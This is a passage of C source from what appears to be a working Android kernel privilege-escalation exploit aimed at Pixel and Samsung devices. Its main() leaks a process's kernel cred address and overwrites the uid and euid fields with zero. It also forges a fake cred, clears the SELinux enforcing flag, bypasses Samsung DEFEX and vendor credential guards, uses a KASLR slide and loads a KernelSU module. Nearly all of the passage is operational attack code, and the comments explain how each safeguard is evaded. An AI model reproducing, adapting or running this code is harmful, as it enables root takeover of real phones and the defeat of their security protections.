                    for (int k = 0; k < 2; k++)
                    {
                        pool_reset();
                        memset(&r, 0, sizeof(r));
                        run_plant(MODULE_NOTIFY_LIST_STATIC + g_slide +
                                      MODULE_NOTIFY_HEAD,
                                  1, PLANT_ZERO, &r, raw);
                        logf("[bsp] notify retry %d ok=%d\n", k + 1, r.ok);
                    }
                }
                logf("[bsp] module_notify_list head %s\n",
                     verified ? "VERIFIED=0" : "NOT-VERIFIED");
                if (!released)
                {
                    logf("[bsp] notify head not verified; releasing finit\n");
                    (void)write(go_fd, "F", 1);
                    released = 1;
                }
            }
            else
            {
                if (write(go_fd, "C", 1) != 1)
                    logf("[!] phase2 ack failed errno=%d\n", errno);
                else
                    released = 1;
            }
        }
        else
            logf("[bsp] phase2 missing (n=%zd magic=%#x)\n", bn, bm.magic);
        if (!released && write(go_fd, "C", 1) != 1)
            logf("[!] phase2 fallback ack failed errno=%d\n", errno);
        if (released && (!need_notify || verified))
            logf("PLANT_CRED_OK\n");
        close(go_fd);

        pf.revents = 0;
        if (poll(&pf, 1, 180000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        close(st_fd);
    }
    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
            logf("[ksu] finit child exit=%#x\n", st);
    }
    if (rn != (ssize_t)sizeof(rep) || rep.magic != CHILD_MAGIC ||
        rep.ksu_ret != 0)
    {
        logf("[-] finit failed ret=%d errno=%d (report n=%zd)\n",
             rn == (ssize_t)sizeof(rep) ? rep.ksu_ret : -1,
             rn == (ssize_t)sizeof(rep) ? rep.ksu_errno : 0, rn);
        logf("FAIL=finit\n");
        if (g_held)
            park_forever("finit failed; held zombies");
        logf("KSU_CHAIN_FAIL\n");
        return 1;
    }
    logf("[ksu] module live\n");
    if (!ksu_module_live())
    {
        logf("[-] module is not live in /proc/modules; refusing "
             "userspace bootstrap\n");
        if (g_held)
            park_forever("module not live; held zombies");
        logf("KSU_CHAIN_FAIL\n");
        return 1;
    }
    logf("MODULE_LOADED\n");
    if (g_held)
        logf("KSU_CHAIN_HELD\n");
    return 0;
}

int main(int argc, char **argv)
{
    unsigned char *raw;
    int shell_mode = 0, leak_only = 0, ids_only = 0;
    const char *conf_path = NULL, *mode = NULL;
    int app_protocol = 0;
    int argi = 1;

    setvbuf(stdout, NULL, _IONBF, 0);
    log_open(argc, argv);
    logf("=== start pid=%d argc=%d argv0=\"%s\" argv1=\"%s\" ===\n",
         getpid(), argc,
         argc > 0 && argv[0] ? argv[0] : "(null)",
         argc > 1 ? argv[1] : "(none)");
    if (argc > 1 && !strcmp(argv[1], "kopatch"))
        return ko_patch_cli(argc - 1, argv + 1);
    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main(argc > 2 ? argv[2] : "verify",
                               argc > 3 && !strcmp(argv[3], "samsung"));

    /*
     * The trigger re-execs this binary with argv[0]="" purely to consume the
     * execve.  Stay alive instead of exiting immediately: killer_fn SIGKILLs
     * the group as soon as the exec'ing tid disappears, so the parent
     * observes CLD_KILLED deterministically instead of racing our own exit
     * (a CLD_EXITED would send the plant down the "harmless retry" path).
     * The wait is bounded so a failed killer cannot leave an orphan behind.
     */
    if (argv[0] && argv[0][0] == '\0')
    {
        struct timespec ts = {.tv_sec = 10, .tv_nsec = 0};

        while (nanosleep(&ts, &ts) && errno == EINTR)
            ;
        _exit(42);
    }

    detect_device();

    while (argi < argc)
    {
        if (!strcmp(argv[argi], "--conf"))
        {
            if (argi + 1 >= argc)
            {
                print_usage(argv[0]);
                return 1;
            }
            conf_path = argv[argi + 1];
            argi += 2;
        }
        else if (!strcmp(argv[argi], "--protocol"))
        {
            if (argi + 1 >= argc)
            {
                print_usage(argv[0]);
                return 1;
            }
            app_protocol = atoi(argv[argi + 1]);
            argi += 2;
        }
        else if (!strcmp(argv[argi], "--samsung"))
        {
            g_samsung_stage = 1;
            argi++;
        }
        else if (!strcmp(argv[argi], "--force"))
        {
            g_force = 1;
            argi++;
        }
        else
        {
            break;
        }
    }
    if (argi < argc)
        mode = argv[argi++];

    if (mode)
    {
        if (!strcmp(mode, "shell"))
            shell_mode = 1;
        else if (!strcmp(mode, "leak"))
            leak_only = 1;
        else if (!strcmp(mode, "permissive"))
            g_selinux_target = 1;
        else if (!strcmp(mode, "ids"))
            ids_only = 1;
        else if (!strcmp(mode, "probe"))
            g_probe = 1;
        else if (!strcmp(mode, "fake"))
            g_fake_stage = 1;
        else if (!strcmp(mode, "cpu") && argi < argc)
            g_cpu = atoi(argv[argi]);
    }

    /*
     * A missing conf means an old app.  A protocol that is present but below
     * APP_PROTOCOL catches a build that learned --conf before this handshake.
     * Protocol 0 is a manual `--conf <file>` invocation (used for probing),
     * which is allowed.
     */
    if (!conf_path || (app_protocol > 0 && app_protocol < APP_PROTOCOL))
    {
        old_app_notice(app_protocol);
        return EXIT_OLD_APP;
    }
    if (load_conf(conf_path))
        return 1;
    if (g_samsung_stage)
    {
        if (!g_cfg.samsung_mode)
        {
            fprintf(stderr,
                    "[-] --samsung requires a samsung_mode=1 profile\n");
            return 1;
        }
        if (!g_fake_stage && !g_selinux_target && !g_probe && !leak_only &&
            !ids_only && !(mode && (!strcmp(mode, "target") ||
                                    !strcmp(mode, "selfcheck"))))
        {
            fprintf(stderr, "[-] --samsung supports "
                    "fake|permissive|leak|probe|ids|target|selfcheck\n");
            return 1;
        }
    }
    logf("[+] device=%s kernel=%s pagesize=%ld profile=%s conf=%s\n",
         g_device, g_kernel, sysconf(_SC_PAGESIZE), g_tgt->name, conf_path);
    /*
     * The conf's task_alloc_bytes describes the factory Image; the running
     * kernel's task_struct_cachep is the authority, because the vendor
     * extension comes from a boot parameter that a firmware may or may not
     * set.  Read it once, before any scan uses it.
     */
    g_task_alloc_runtime = slabinfo_task_struct_size();
    if (g_task_alloc_runtime && g_task_alloc_runtime != TASK_ALLOC_BYTES)
        logf("[+] task_struct cache object=%#llx differs from conf "
             "task_alloc_bytes=%#llx; scanning for the runtime size\n",
             g_task_alloc_runtime, (unsigned long long)TASK_ALLOC_BYTES);
    else if (!g_task_alloc_runtime)
        logf("[!] task_struct not in slabinfo; task scan limited to the "
             "conf's size\n");
    if (g_force)
    {
        logf("[!] FORCE MODE: profile gates are logged, not enforced.\n");
        logf("[!] This profile was not derived for this kernel.  A run that"
             " does not match will most likely hang the plant or fail at the"
             " slab stage; stop here if you wanted a real result.\n");
    }
    if (g_samsung_stage)
        logf("[+] samsung endgame enabled (package=%s defex=%#llx)\n",
             g_cfg.samsung_package, DEFEX_CREDS_HASH_STATIC);

    /* Lets the app confirm a downloaded binary targets this exact build.
     * Keep target=lynx for the app's existing check. */
    if (mode && !strcmp(mode, "selfcheck"))
        return selfcheck_profile() ? 1 : 0;
    if (mode && !strcmp(mode, "target"))
    {
        printf("target=lynx\ndevice=%s\nkernel=%s\npagesize=%lu\n"
               "profile=%s\nconf=%s\ntimer_site=%#llx\nprotocol=%d\n"
               "samsung=%d\n%s\n%s\n%s\n",
               g_device, g_kernel, (unsigned long)PAGE, g_tgt->name,
               conf_path, (unsigned long long)STATIC_TIMER_SITE,
               APP_PROTOCOL, g_cfg.samsung_mode, TIMER_PROTOCOL_MARKER,
               TIMER_SAMSUNG_MARKER, TIMER_FORCE_MARKER);
        return 0;
    }

    raw = malloc(48u << 20);
    if (!raw)
        return 1;

    {
        struct rlimit rl;

        if (!getrlimit(RLIMIT_NOFILE, &rl))
        {
            rl.rlim_cur = rl.rlim_max;
            if (rl.rlim_cur > 65536)
                rl.rlim_cur = 65536;
            (void)setrlimit(RLIMIT_NOFILE, &rl);
        }
    }

    g_cpu = pin_trigger_cpu(g_cpu);
    logf("[+] pid=%d cpu=%d mode shell=%d fake=%d probe=%d leak=%d ids=%d\n",
         getpid(), g_cpu, shell_mode, g_fake_stage, g_probe, leak_only,
         ids_only);
    /* The Pixel default is 7 KB per CPU; the trace reads need 8 MB. */
    if (wr(TR "/buffer_size_kb", "8192\n"))
        logf("[!] buffer_size_kb write failed\n");
    enable_events();
    kick_rss();
    usleep(50000);

    if (discover_page_types(raw) != 0)
        return 1;
    if (ids_only)
        return 0;
    if (g_probe)
    {
        run_probe(raw);
        return 0;
    }

    g_base = calibrate_base(raw);
    if (!g_base)
    {
        logf("[-] base calibration failed\n");
        return 1;
    }
    prefill_timers(PREFILL_TIMERS);

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, &C, &go_fd, &st_fd, shell_mode,
                                     &g_child_task);
    if (!R)
    {
        logf("[-] cred leak failed\n");
        return 1;
    }
    logf("[+] child=%d cred=%#llx target=%#llx\n", C, R, R + 8);
    if (leak_only)
    {
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[+] leak-only run complete\n");
        return 0;
    }
    if (g_fake_stage)
        write_ksu_script();
    g_pool = g_pool_a; /* each plant fills its active pool on entry */
    ensure_raw();

    {
        const char *ksu_mode = getenv("CVE_KSU_MODE");

        if (ksu_mode && !strcmp(ksu_mode, "1"))
            return run_ksu_chain(C, R, go_fd, st_fd, raw);
    }

    if (g_selinux_target)
    {
        /*
         * SELinux is the only thing a uid-0 shell without capabilities
         * cannot switch off through /sys/fs/selinux.  Clear the kernel's
         * enforcing flag with one plant (fresh process, so this is the
         * first write of the run), leaving a later uid-0 shell able to
         * rewrite /data/property/persistent_properties.
         */
        struct plant_res r;

        memset(&r, 0, sizeof(r));
        for (int a = 0; a < 3 && !r.ok; a++)
        {
            logf("[+] permissive plant attempt %d/3\n", a + 1);
            /* Fresh queues per attempt: a retry that starts inside the
             * previous attempt's full queues sends only EAGAIN and can never
             * reclaim the freed slab. */
            pool_reset();
            run_plant(0, 1, 0, &r, raw);
        }
        if (!r.ok)
            park_forever("selinux write failed");
        logf("[+] permissive done\n");
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        return 0;
    }

    if (!g_fake_stage)
    {
        if (vendor_conf_enabled())
            vr_neutralize(raw);
        /*
         * Two zero words, both written into the child's live cred while it
         * is blocked on the go pipe:
         *
         *   cred+uid_off  -> uid, gid
         *   cred+euid_off -> euid, egid
         *
         * The second write is what lets the child skip setuid(0).  A vendor
         * credential guard (BBK secureguard family) kills the task on the
         * syscall exit when a uid-2000 caller raises euid to 0; the kill is
         * silent, so the run looks like a plant failure (`child report
         * missing`, `child exit status=0`).  Writing euid in place is the
         * same primitive as the uid write and no syscall observes it.
         */
        const struct
        {
            unsigned long long off;
            const char *what;
            int idx;
        } stages[] = {
            {CRED_UID_OFF, "uid", 0},
            {CRED_EUID_OFF, "euid", 1},
        };

        for (unsigned s = 0; s < sizeof(stages) / sizeof(stages[0]); s++)
        {
            struct plant_res r;
            int landed = 0;

            for (int a = 0; a < 6 && !landed; a++)
            {
                int id;

                memset(&r, 0, sizeof(r));
                logf("[+] %s plant attempt %d/6\n", stages[s].what, a + 1);
                /* Fresh queues per attempt: the previous attempt's payloads
                 * are dead weight, and a burst that starts inside full
                 * queues sends only EAGAIN and can never reclaim. */
                pool_reset();
                run_plant(R + stages[s].off, 1, 0, &r, raw);
                if (!r.ok)
                    continue;
                /*
                 * run_plant() only proves the victim slab was reclaimed; a
                 * late free can recycle the page after the burst, so the
                 * erase already passed.  /proc is the ground truth for both
                 * words, and a missed one is retried.
                 */
                id = proc_id(C, "\nUid:", stages[s].idx);
                if (id == 0)
                {
                    landed = 1;
                    break;
                }
                logf("[!] %s plant %d left child %s=%d; retrying\n",
                     stages[s].what, a + 1, stages[s].what, id);
            }
            if (!landed)
                park_forever(stages[s].idx ? "no euid plant"
                                           : "no successful plant");
        }
    }
    else
    {
        struct plant_res fc;

        if (!g_child_task)
            park_forever("child task not leaked");
        memset(&fc, 0, sizeof(fc));
        if (!g_slide)
            park_forever("no KASLR slide");
        if (g_samsung_stage)
        {
            /*
             * Samsung DEFEX: task_defex_check_creds() looks this pid up in
             * creds_fast_hash and compares the stored uid with the forged
             * one.  A NULL bucket entry makes get_task_creds() return uid 0,
             * which matches the forged cred, so the violation check passes.
             * Clear it before the cred swap, in the same order as the
             * tested SamTimer chain; the child is still blocked on the go
             * pipe, so it cannot be checked before this write lands.
             */
            if (stage_write(DEFEX_CREDS_HASH_STATIC + g_slide +
                                (unsigned long long)C * 8,
                            0, "defex_hash", raw, NULL))
                park_forever("defex hash clear failed");
            logf("[+] DEFEX creds_hash[%d] cleared\n", C);
        }
        /*
         * Point task->cred at the fake cred inside the reclaimed page.  The
         * fake cred sits at node+0x18, so rb_erase publishes it through
         * *target while its own stores land on gid/suid, which
         * posix_cpu_timers_exit then zeroes.  euid and the capability set
         * are never touched, so only uid needs the explicit repair write.
         */
        if (stage_write(g_child_task + OFF_TASK_CRED, 2, "fake_cred",
                        raw, &fc))
            park_forever("fake cred write failed");
        logf("[+] fake cred A=%#llx selinux_state=%#llx\n", fc.A,
             SELINUX_STATE_STATIC + g_slide);
        if (stage_write(SELINUX_STATE_STATIC + g_slide - 7, 0,
                        "selinux", raw, NULL))
            park_forever("selinux write failed");
        if (read_panic_on_warn() != 0 &&
            stage_write(PANIC_ON_WARN_STATIC + g_slide, 0,
                        "panic_on_warn", raw, NULL))
            park_forever("panic_on_warn write failed");
        /*
         * rb_erase finishes with rb_set_parent_color(child, parent, RB_BLACK),
         * which stores parent|1 into the fake cred's first 8 bytes.  usage
         * takes the low half; uid takes the high half, i.e. the high 32 bits
         * of a kernel address (0xffffff80/0xffffff88, read back as a negative
         * uid).  SamTimer has always repaired uid/euid after the erase; do it
         * on every fake-cred path, because a non-zero uid turns the worker's
         * execve() into a setuid transition and cap_bprm then intersects the
         * permitted set with the stale one.
         */
        if (stage_write(fc.A + CRED_UID_OFF, 0, "fake_uid", raw, NULL))
            park_forever("fake uid fix failed");
        if (stage_write(fc.A + CRED_EUID_OFF, 0, "fake_euid", raw, NULL))
            park_forever("fake euid fix failed");
    }
    logf("[+] cred writes landed, waking child\n");

    send_go_msg(go_fd, 'A');
    close(go_fd);

    {
        struct child_report rep;
        struct pollfd pf = {.fd = st_fd, .events = POLLIN};
        ssize_t rn = -1;

        if (poll(&pf, 1, 10000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        close(st_fd);
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
        {
            logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d "
                 "resuid=%d/%d/%d\n",
                 rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                 rep.ruid, rep.reuid, rep.rsuid);
            if (rep.skipped)
                logf("[+] setuid(0) not issued: euid was planted\n");
            if (rep.reuid != 0)
                logf("[!] child did not reach euid 0\n");
        }
        else
        {
            logf("[!] child report missing (n=%zd); the child died before it "
                 "could report\n", rn);
        }
    }

    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
            logf("[+] child exit status=%#x\n", st);
    }
    if (g_fake_stage)
        park_forever("fake cred page held; reboot to clean");
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}
